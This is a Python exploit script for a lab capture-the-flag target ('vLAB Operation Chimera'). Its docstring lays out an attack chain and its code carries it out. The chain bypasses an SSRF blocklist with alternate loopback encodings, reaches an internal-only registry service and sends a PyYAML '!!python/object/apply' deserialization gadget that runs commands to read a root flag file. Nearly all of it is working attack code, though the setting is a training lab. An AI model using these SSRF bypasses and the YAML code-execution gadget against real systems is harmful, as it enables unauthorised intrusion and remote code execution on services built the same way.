#!/usr/bin/env python3
"""
vLAB Operation Chimera — Phase 1: Foothold (Cortex ML Platform) — WEB
Target: 172.17.2.10 (nginx front, Flask app)

Chain:
1. Log in with the demo creds advertised on /login (guest/guest).
2. The operator dashboard has a "Model Manifest Health Check" calling
   GET /api/fetch?url=<url> — an SSRF with a naive substring blocklist
   (rejects literal "127.0.0.1" / "localhost" strings) that is trivially
   bypassed with alternate loopback encodings: 0.0.0.0, 127.1, the
   decimal form 2130706433, or an octal octet like 0177.0.0.1.
2. Port-scanned the app's own host through the SSRF (fetching
   http://127.1:<port>/ for a range of ports) and found an internal-only
   "cortex-registry" service on 127.0.0.1:5001 not reachable externally —
   its landing page itself leaks a decoy "checkpoint" token
   (vLAB{..._cp_...}), a red herring, not the real flag.
3. Fuzzed registry paths through the SSRF and found
   GET /registry/import?manifest=<value> -> "manifest required" without
   the param, and with it the registry YAML-parses the manifest value
   and echoes the parsed object back ("imported: {...}") — confirming
   unsafe `yaml.load()` (not `safe_load`) on fully attacker-controlled
   input, reachable only via the SSRF (the registry itself is not
   internet-facing).
4. Used a PyYAML `!!python/object/apply` deserialization gadget to get
   arbitrary code execution inside the registry process:
     !!python/object/apply:subprocess.check_output [['cat','/root/flag.txt']]
   The registry's stdout-equivalent ("imported: <result>") directly
   returns the flag.

No RCE on the public-facing app itself was needed — the vulnerable sink
lives entirely on the SSRF-only internal registry.
"""
import subprocess
import urllib.parse

APP = "http://172.17.2.10"
COOKIE_JAR = "/tmp/cj.txt"


def dkr(cmd: str) -> str:
    r = subprocess.run(["docker", "exec", "vlab", "bash", "-c", cmd],
                        capture_output=True, text=True, timeout=15)
    return r.stdout.strip()


def login():
    dkr(f"curl -s -m 10 -c {COOKIE_JAR} -b {COOKIE_JAR} "
        f"-d 'username=guest&password=guest' {APP}/login -L -o /dev/null")


def fetch_via_ssrf(internal_url: str) -> str:
    enc = urllib.parse.quote(internal_url, safe="")
    return dkr(f"curl -s -m 10 -b {COOKIE_JAR} '{APP}/api/fetch?url={enc}'")


def registry_import(manifest_value: str) -> str:
    return fetch_via_ssrf(
        f"http://127.1:5001/registry/import?manifest={manifest_value}"
    )


if __name__ == "__main__":
    login()
    gadget = (
        "!!python/object/apply:subprocess.check_output "
        "[['cat','/root/flag.txt']]"
    )
    out = registry_import(urllib.parse.quote(gadget, safe=""))
    print(out)
    if "vLAB{" in out:
        start = out.index("vLAB{")
        end = out.index("}", start) + 1
        print(f"[+] FLAG: {out[start:end]}")
